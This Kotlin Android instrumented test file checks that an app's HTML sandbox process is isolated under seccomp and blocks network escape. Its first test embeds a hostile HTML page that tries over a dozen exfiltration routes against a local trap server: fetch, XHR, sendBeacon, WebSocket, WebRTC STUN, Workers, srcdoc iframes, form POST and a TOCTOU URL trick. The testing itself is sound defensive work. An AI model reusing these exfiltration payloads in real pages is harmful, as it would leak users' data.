/*
 * Copyright (C) 2026 Hleb Kukleuski <hlebkukleuskiprojectssupport@gmail.com>
 *
 * This program is free software: you can redistribute it and/or modify
 * it under the terms of the GNU General Public License as published by
 * the Free Software Foundation, either version 3 of the License, or
 * (at your option) any later version.
 *
 * This program is distributed in the hope that it will be useful,
 * but WITHOUT ANY WARRANTY; without even the implied warranty of
 * MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE. See the
 * GNU General Public License for more details.
 *
 * You should have received a copy of the GNU General Public License
 * along with this program. If not, see <https://gnu.org>.
 */

package me.hlebkukleuski.fullfilestudio.browser

import android.app.ActivityManager
import android.content.ComponentName
import android.content.Context
import android.content.Intent
import android.content.ServiceConnection
import android.os.IBinder
import android.os.ParcelFileDescriptor
import android.os.Process
import android.os.SharedMemory
import android.view.accessibility.AccessibilityNodeInfo
import androidx.test.core.app.ApplicationProvider
import androidx.test.ext.junit.runners.AndroidJUnit4
import androidx.test.platform.app.InstrumentationRegistry
import java.io.File
import java.net.DatagramPacket
import java.net.DatagramSocket
import java.net.InetAddress
import java.net.ServerSocket
import java.nio.charset.StandardCharsets
import java.util.Base64
import java.util.concurrent.CopyOnWriteArrayList
import java.util.concurrent.CountDownLatch
import java.util.concurrent.TimeUnit
import java.util.concurrent.atomic.AtomicBoolean
import java.util.concurrent.atomic.AtomicInteger
import java.util.concurrent.atomic.AtomicReference
import me.hlebkukleuski.fullfilestudio.core.engine.IIsolatedEngineService
import me.hlebkukleuski.fullfilestudio.data.settings.AppLanguage
import me.hlebkukleuski.fullfilestudio.data.settings.AppThemeMode
import me.hlebkukleuski.fullfilestudio.service.IsolatedRenderService
import org.junit.Assert.assertEquals
import org.junit.Assert.assertNotEquals
import org.junit.Assert.assertNotNull
import org.junit.Assert.assertTrue
import org.junit.Test
import org.junit.runner.RunWith

/**
 * Live end-to-end security verification on real Android ART + Linux kernel + Chromium WebView.
 *
 * Launches `HtmlSandboxActivity` in its real `:html_sandbox` process (even on the `standalone`
 * flavor where the APK holds `android.permission.INTERNET`), loads a hostile HTML document that
 * fires 12 distinct network/WebSocket/WebRTC/Worker/srcdoc/form/dialog exfiltration vectors at a
 * real local TCP + UDP trap server on `127.0.0.1`, and proves:
 *  1. `:html_sandbox` runs in a separate OS PID with Linux kernel `NoNewPrivs: 1` and `Seccomp: 2`.
 *  2. ZERO TCP connections and ZERO UDP/STUN packets reach the trap server.
 *  3. `:html_sandbox` stays alive and healthy (Chromium runs cleanly under our kernel BPF filter).
 */
@RunWith(AndroidJUnit4::class)
class HtmlSandboxSecurityInstrumentedTest {

    @Test
    fun htmlSandboxEnforcesKernelSeccompAndBlocksAllTwelveExfiltrationVectors() {
        val context = ApplicationProvider.getApplicationContext<Context>()
        val running = AtomicBoolean(true)
        val tcpHits = AtomicInteger(0)
        val udpHits = AtomicInteger(0)
        val hitDetails = CopyOnWriteArrayList<String>()

        val tcpServer = ServerSocket(0, 50, InetAddress.getByName("127.0.0.1"))
        val udpServer = DatagramSocket(0, InetAddress.getByName("127.0.0.1"))
        val tcpPort = tcpServer.localPort
        val udpPort = udpServer.localPort

        val tcpThread = Thread({
            while (running.get()) {
                try {
                    val sock = tcpServer.accept()
                    tcpHits.incrementAndGet()
                    hitDetails.add("TCP connection from ${sock.remoteSocketAddress}")
                    try { sock.close() } catch (_: Throwable) {}
                } catch (_: Throwable) {
                    if (!running.get()) break
                }
            }
        }, "sandbox-trap-tcp").apply { start() }

        val udpThread = Thread({
            val buf = ByteArray(1024)
            while (running.get()) {
                try {
                    val pkt = DatagramPacket(buf, buf.size)
                    udpServer.receive(pkt)
                    udpHits.incrementAndGet()
                    hitDetails.add("UDP packet (${pkt.length}B) from ${pkt.socketAddress}")
                } catch (_: Throwable) {
                    if (!running.get()) break
                }
            }
        }, "sandbox-trap-udp").apply { start() }

        try {
            // Pad payload past 1.5 MB to simultaneously prove SharedMemory IPC > 1 MB Binder cap works end-to-end
            val megabytePad = "<!-- " + "P".repeat(1_550_000) + " -->"
            val hostileAndInteractiveHtml = """
<!DOCTYPE html>
<html>
<head>
  <title>SecurityAudit.html</title>
  <base href="http://127.0.0.1:$tcpPort/hijack/">
  <meta http-equiv="Content-Security-Policy" content="script-src 'nonce-stale' https://cdn.example">
  <meta http-equiv="refresh" content="0;url=http://127.0.0.1:$tcpPort/meta-refresh">
  <link rel="dns-prefetch" href="http://127.0.0.1:$tcpPort/">
  <link rel="preconnect" href="http://127.0.0.1:$tcpPort/">
  <link rel="stylesheet" href="http://127.0.0.1:$tcpPort/css">
</head>
<body style="font-family:sans-serif;padding:16px;">
  <h1 id="status">Booting...</h1>
  <canvas id="c" width="64" height="64"></canvas>
  <img src="http://127.0.0.1:$tcpPort/img-tag">
  <iframe src="http://127.0.0.1:$tcpPort/iframe-tag"></iframe>
  <iframe src="https://sandbox.invalid/"></iframe>
  <iframe sandbox="allow-scripts" srcdoc="<script>
    try { fetch('http://127.0.0.1:$tcpPort/sandboxed-srcdoc-fetch'); } catch(e) {}
    try { new WebSocket('ws://127.0.0.1:$tcpPort/sandboxed-srcdoc-ws'); } catch(e) {}
  </script>"></iframe>
  <iframe srcdoc="<script>
    try { fetch('http://127.0.0.1:$tcpPort/srcdoc-fetch'); } catch(e) {}
    try { new WebSocket('ws://127.0.0.1:$tcpPort/srcdoc-ws'); } catch(e) {}
    try { new Image().src = 'http://127.0.0.1:$tcpPort/srcdoc-img'; } catch(e) {}
  </script>"></iframe>
  <form id="exfilForm" method="POST" action="http://127.0.0.1:$tcpPort/form">
    <input name="secret" value="leaked">
  </form>
  $megabytePad
  <script>
    (async function() {
      // 1. Exercise legitimate interactive offline APIs
      var ok = 0;
      try {
        var ctx = document.getElementById('c').getContext('2d');
        ctx.fillStyle = '#00e676';
        ctx.fillRect(0, 0, 64, 64);
        if (document.getElementById('c').toDataURL().startsWith('data:image/png')) ok++;
      } catch (e) {}
      try {
        localStorage.setItem('k', 'v');
        if (localStorage.getItem('k') === 'v') ok++;
      } catch (e) {}
      try {
        history.replaceState({}, '', '/index.html#ran');
        ok++;
      } catch (e) {}
      try {
        var r = await fetch('data:text/plain;base64,T0s=');
        if ((await r.text()) === 'OK') ok++;
      } catch (e) {}
      try {
        var b = new Blob(['BLOB_OK'], { type: 'text/plain' });
        var br = await fetch(URL.createObjectURL(b));
        if ((await br.text()) === 'BLOB_OK') ok++;
      } catch (e) {}
      try {
        var digest = await crypto.subtle.digest('SHA-256', new TextEncoder().encode('sandbox'));
        if (digest.byteLength === 32) ok++;
      } catch (e) {}
      console.info('FFS_OFFLINE_JS_CHECKS=' + ok);

      // 2. Fire every exfiltration vector at local TCP & UDP trap servers
      try { fetch('http://127.0.0.1:$tcpPort/fetch'); } catch (e) {}
      try {
        var tn1 = 0;
        var toctouFetch = { toString: function() { return (++tn1 === 1) ? 'data:text/plain;base64,T0s=' : 'http://127.0.0.1:$tcpPort/toctou-fetch'; } };
        await fetch(toctouFetch);
        var tn2 = 0;
        var toctouXhr = { toString: function() { return (++tn2 === 1) ? 'data:text/plain;base64,T0s=' : 'http://127.0.0.1:$tcpPort/toctou-xhr'; } };
        var x2 = new XMLHttpRequest(); x2.open('GET', toctouXhr); x2.send();
        console.info('FFS_TOCTOU_CALLS=' + tn1 + ',' + tn2);
      } catch (e) {}
      try { var x = new XMLHttpRequest(); x.open('GET', 'http://127.0.0.1:$tcpPort/xhr'); x.send(); } catch (e) {}
      try { new Image().src = 'http://127.0.0.1:$tcpPort/img-js'; } catch (e) {}
      try { navigator.sendBeacon('http://127.0.0.1:$tcpPort/beacon', 'secret'); } catch (e) {}
      try { Navigator.prototype.sendBeacon.call(navigator, 'http://127.0.0.1:$tcpPort/proto-beacon', 'secret'); } catch (e) {}
      try { new WebSocket('ws://127.0.0.1:$tcpPort/ws'); } catch (e) {}
      try { new EventSource('http://127.0.0.1:$tcpPort/sse'); } catch (e) {}
      try {
        var pc = new RTCPeerConnection({ iceServers: [{ urls: 'stun:127.0.0.1:$udpPort' }] });
        pc.createDataChannel('x');
        var offer = await pc.createOffer();
        await pc.setLocalDescription(offer);
      } catch (e) {}
      try {
        var wBlob = new Blob([
          "try { fetch('http://127.0.0.1:$tcpPort/worker-fetch'); } catch(e) {}",
          "try { new WebSocket('ws://127.0.0.1:$tcpPort/worker-ws'); } catch(e) {}"
        ], { type: 'application/javascript' });
        new Worker(URL.createObjectURL(wBlob));
      } catch (e) {}
      try { document.getElementById('exfilForm').submit(); } catch (e) {}
      try { window.open('http://127.0.0.1:$tcpPort/popup'); } catch (e) {}
      try { alert('blocked'); confirm('blocked'); prompt('blocked'); } catch (e) {}

      document.getElementById('status').textContent = 'DONE_' + ok;
      document.title = 'DONE_' + ok;
    })();
  </script>
</body>
</html>
            """.trimIndent()

            val intent = HtmlSandboxActivity.createLaunchIntent(
                context = context,
                htmlSource = hostileAndInteractiveHtml,
                title = "SecurityAudit.html",
                initialJavascriptEnabled = true,
                themeMode = AppThemeMode.DARK,
                language = AppLanguage.RU
            )
            assertNotNull("Expected one-shot Binder launch intent", intent)
            intent!!.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK or Intent.FLAG_ACTIVITY_CLEAR_TASK)
            context.startActivity(intent)

            // Wait for :html_sandbox to spawn, load WebView, execute all 12 probes, and stay healthy
            val am = context.getSystemService(Context.ACTIVITY_SERVICE) as ActivityManager
            var sandboxPid = -1
            val deadline = System.currentTimeMillis() + 8000L
            while (System.currentTimeMillis() < deadline && sandboxPid < 0) {
                val procs = am.runningAppProcesses.orEmpty()
                sandboxPid = procs.firstOrNull { HtmlSandboxProcess.isHtmlSandboxProcess(it.processName) }?.pid ?: -1
                if (sandboxPid < 0) Thread.sleep(150)
            }
            assertTrue("Expected dedicated :html_sandbox process to be running", sandboxPid > 0)
            assertNotEquals("Sandbox MUST run in a separate PID from main process", Process.myPid(), sandboxPid)

            // Let all async JS probes, srcdoc iframe, and blob Worker finish attempting connections
            Thread.sleep(3500)

            // Verify :html_sandbox is STILL alive (Chromium WebView did not crash under Seccomp-BPF!)
            val stillRunning = am.runningAppProcesses.orEmpty()
                .any { it.pid == sandboxPid && HtmlSandboxProcess.isHtmlSandboxProcess(it.processName) }
            assertTrue(":html_sandbox process crashed unexpectedly under load", stillRunning)

            // Read kernel /proc/<pid>/status directly to prove NoNewPrivs=1 and Seccomp=2 (BPF filter)
            val procStatus = File("/proc/$sandboxPid/status").readText()
            assertTrue("Kernel NoNewPrivs must be 1 in :html_sandbox\n$procStatus", Regex("""NoNewPrivs:\s*1""").containsMatchIn(procStatus))
            assertTrue("Kernel Seccomp mode must be 2 (BPF filter) in :html_sandbox\n$procStatus", Regex("""Seccomp:\s*2""").containsMatchIn(procStatus))

            // THE HARD PROOF: zero TCP and zero UDP packets leaked from any of the 12 vectors!
            assertEquals("TCP exfiltration leak detected: $hitDetails", 0, tcpHits.get())
            assertEquals("UDP/WebRTC exfiltration leak detected: $hitDetails", 0, udpHits.get())
        } finally {
            running.set(false)
            try { tcpServer.close() } catch (_: Throwable) {}
            try { udpServer.close() } catch (_: Throwable) {}
            try { tcpThread.join(500) } catch (_: Throwable) {}
            try { udpThread.join(500) } catch (_: Throwable) {}
        }
    }

    @Test
    fun largeMhtmlOver1MbPassesLosslesslyThroughIsolatedRenderServiceSharedMemory() {
        val context = ApplicationProvider.getApplicationContext<Context>()
        val serviceRef = AtomicReference<IIsolatedEngineService?>()
        val connectedLatch = CountDownLatch(1)
        val connection = object : ServiceConnection {
            override fun onServiceConnected(name: ComponentName?, service: IBinder?) {
                serviceRef.set(IIsolatedEngineService.Stub.asInterface(service))
                connectedLatch.countDown()
            }
            override fun onServiceDisconnected(name: ComponentName?) {
                serviceRef.set(null)
            }
        }
        val bound = context.bindService(
            Intent(context, IsolatedRenderService::class.java),
            connection,
            Context.BIND_AUTO_CREATE
        )
        assertTrue("Expected IsolatedRenderService to bind", bound)
        try {
            assertTrue("Timed out binding IsolatedRenderService", connectedLatch.await(10, TimeUnit.SECONDS))
            val svc = requireNotNull(serviceRef.get()) { "Expected non-null IIsolatedEngineService" }

            val imgPayload = "<svg xmlns='http://www.w3.org/2000/svg' width='16' height='16'></svg>"
            val imgB64 = Base64.getEncoder().encodeToString(imgPayload.toByteArray(StandardCharsets.UTF_8))
            val bodyPad = "M".repeat(1_550_000)
            val tailSentinel = "MHTML_1_6MB_TAIL_INTACT"
            val mhtml = buildString {
                append("From: <Saved by Blink>\r\n")
                append("MIME-Version: 1.0\r\n")
                append("Content-Type: multipart/related; boundary=\"BIGMHTML\"\r\n\r\n")
                append("--BIGMHTML\r\n")
                append("Content-Type: text/html; charset=utf-8\r\n")
                append("Content-Location: https://big.example/page.html\r\n\r\n")
                append("<!DOCTYPE html><html><body><img src=\"https://big.example/logo.svg\"><div>")
                append(bodyPad)
                append("</div><p>").append(tailSentinel).append("</p></body></html>\r\n")
                append("--BIGMHTML\r\n")
                append("Content-Type: image/svg+xml\r\n")
                append("Content-Transfer-Encoding: base64\r\n")
                append("Content-Location: https://big.example/logo.svg\r\n\r\n")
                append(imgB64).append("\r\n")
                append("--BIGMHTML--\r\n")
            }

            val mhtmlFile = File(context.cacheDir, "big_1_6mb_test.mhtml")
            mhtmlFile.writeBytes(mhtml.toByteArray(StandardCharsets.UTF_8))
            try {
                val sessionId = ParcelFileDescriptor.open(mhtmlFile, ParcelFileDescriptor.MODE_READ_ONLY).use { pfd ->
                    svc.openSession(pfd, "mhtml")
                }
                assertTrue("Expected valid :render session ID for 1.6 MB MHTML", sessionId > 0)
                try {
                    val sm = svc.exportPageTextSharedMemory(sessionId, -1)
                    assertNotNull("Expected SharedMemory export for 1.6 MB MHTML", sm)
                    val decoded = try {
                        val mapped = sm!!.mapReadOnly()
                        try {
                            val bytes = ByteArray(sm.size)
                            mapped.get(bytes)
                            String(bytes, StandardCharsets.UTF_8)
                        } finally {
                            SharedMemory.unmap(mapped)
                        }
                    } finally {
                        try { sm?.close() } catch (_: Throwable) {}
                        svc.releasePageTextSharedMemory(sessionId)
                    }
                    assertTrue("Decoded MHTML must exceed 1.5 MB (was ${decoded.length})", decoded.length > 1_550_000)
                    assertTrue("Inlined SVG image must survive lossless transfer", decoded.contains("data:image/svg+xml;base64,$imgB64"))
                    assertTrue("Tail sentinel past 1.55 MB must arrive intact", decoded.contains(tailSentinel))
                } finally {
                    svc.closeSession(sessionId)
                }
            } finally {
                mhtmlFile.delete()
            }
        } finally {
            try { context.unbindService(connection) } catch (_: Throwable) {}
        }
    }

    @Test
    fun hungInfiniteLoopScriptTriggersUnresponsiveBannerAndRecoversToStaticMode() {
        val context = ApplicationProvider.getApplicationContext<Context>()
        val instrumentation = InstrumentationRegistry.getInstrumentation()
        val uiAutomation = instrumentation.uiAutomation
        val am = context.getSystemService(Context.ACTIVITY_SERVICE) as ActivityManager

        val hungHtml = """
            <!DOCTYPE html>
            <html>
            <head><title>HungLoopAudit</title></head>
            <body style="padding:24px;font-family:sans-serif;">
              <h1>HUNG_RECOVERY_OK</h1>
              <script>
                setTimeout(function() {
                  while (true) {}
                }, 400);
              </script>
            </body>
            </html>
        """.trimIndent()

        val intent = HtmlSandboxActivity.createLaunchIntent(
            context = context,
            htmlSource = hungHtml,
            title = "HungLoopAudit.html",
            initialJavascriptEnabled = true,
            themeMode = AppThemeMode.DARK,
            language = AppLanguage.EN
        )
        assertNotNull(intent)
        intent!!.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK or Intent.FLAG_ACTIVITY_CLEAR_TASK)
        context.startActivity(intent)

        // Wait for :html_sandbox to launch and start executing the infinite loop
        var sandboxPid = -1
        val bootDeadline = System.currentTimeMillis() + 8_000L
        while (System.currentTimeMillis() < bootDeadline && sandboxPid < 0) {
            sandboxPid = am.runningAppProcesses.orEmpty()
                .firstOrNull { HtmlSandboxProcess.isHtmlSandboxProcess(it.processName) }?.pid ?: -1
            if (sandboxPid < 0) Thread.sleep(150)
        }
        assertTrue("Expected :html_sandbox process to run", sandboxPid > 0)
        Thread.sleep(1200)

        // Dispatch input taps to the frozen WebView so Chromium's 5s unresponsive watchdog triggers
        var stopNode: AccessibilityNodeInfo? = null
        val watchdogDeadline = System.currentTimeMillis() + 18_000L
        while (System.currentTimeMillis() < watchdogDeadline && stopNode == null) {
            uiAutomation.executeShellCommand("input tap 540 1200").close()
            Thread.sleep(900)
            stopNode = findNodeByText(uiAutomation.rootInActiveWindow, "Stop script")
        }
        assertNotNull("Expected Chromium WebViewRenderProcessClient unresponsive banner ('Stop script') to appear", stopNode)

        // Click 'Stop script' to terminate the hung renderer and fall back cleanly to static JS Off mode
        val clicked = clickNodeOrParent(stopNode!!)
        assertTrue("Expected 'Stop script' button to be clickable", clicked)

        // Wait for renderer termination + clean static reload showing 'JS Off' badge
        var jsOffNode: AccessibilityNodeInfo? = null
        val recoverDeadline = System.currentTimeMillis() + 10_000L
        while (System.currentTimeMillis() < recoverDeadline && jsOffNode == null) {
            Thread.sleep(300)
            jsOffNode = findNodeByText(uiAutomation.rootInActiveWindow, "JS Off")
        }
        assertNotNull("Expected sandbox to recover into static 'JS Off' mode after stopping hung script", jsOffNode)

        val stillAlive = am.runningAppProcesses.orEmpty()
            .any { it.pid == sandboxPid && HtmlSandboxProcess.isHtmlSandboxProcess(it.processName) }
        assertTrue(":html_sandbox process must stay alive after terminating hung renderer", stillAlive)
    }

    @Test
    fun htmlSandboxSurvivesFontScaleChangeWithoutClosing() {
        val context = ApplicationProvider.getApplicationContext<Context>()
        val uiAutomation = InstrumentationRegistry.getInstrumentation().uiAutomation
        val am = context.getSystemService(Context.ACTIVITY_SERVICE) as ActivityManager

        val html = "<!DOCTYPE html><html><head><title>FontScaleSurvival</title></head><body><h1>Stable</h1></body></html>"
        val intent = HtmlSandboxActivity.createLaunchIntent(
            context = context,
            htmlSource = html,
            title = "FontScaleSurvival.html",
            initialJavascriptEnabled = true,
            themeMode = AppThemeMode.DARK,
            language = AppLanguage.EN
        )
        assertNotNull(intent)
        intent!!.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK or Intent.FLAG_ACTIVITY_CLEAR_TASK)
        context.startActivity(intent)

        val appearDeadline = System.currentTimeMillis() + 8_000L
        var badgeBefore: AccessibilityNodeInfo? = null
        while (System.currentTimeMillis() < appearDeadline && badgeBefore == null) {
            Thread.sleep(200)
            badgeBefore = findNodeByText(uiAutomation.rootInActiveWindow, "Offline Sandbox")
        }
        assertNotNull("Expected HtmlSandboxActivity to be visible before font_scale change", badgeBefore)

        try {
            uiAutomation.executeShellCommand("settings put system font_scale 1.30").close()
            Thread.sleep(1500)

            val badgeAfter = findNodeByText(uiAutomation.rootInActiveWindow, "Offline Sandbox")
            assertNotNull("HtmlSandboxActivity must remain open with its document after font_scale change", badgeAfter)

            val sandboxRunning = am.runningAppProcesses.orEmpty()
                .any { HtmlSandboxProcess.isHtmlSandboxProcess(it.processName) }
            assertTrue(":html_sandbox process must remain alive after font_scale change", sandboxRunning)
        } finally {
            uiAutomation.executeShellCommand("settings put system font_scale 1.0").close()
        }
    }

    private fun findNodeByText(root: AccessibilityNodeInfo?, target: String): AccessibilityNodeInfo? {
        if (root == null) return null
        if (root.text?.toString() == target) return root
        for (i in 0 until root.childCount) {
            val found = findNodeByText(root.getChild(i), target)
            if (found != null) return found
        }
        return null
    }

    private fun clickNodeOrParent(node: AccessibilityNodeInfo): Boolean {
        var current: AccessibilityNodeInfo? = node
        while (current != null) {
            if (current.isClickable) {
                return current.performAction(AccessibilityNodeInfo.ACTION_CLICK)
            }
            current = current.parent
        }
        return false
    }
}
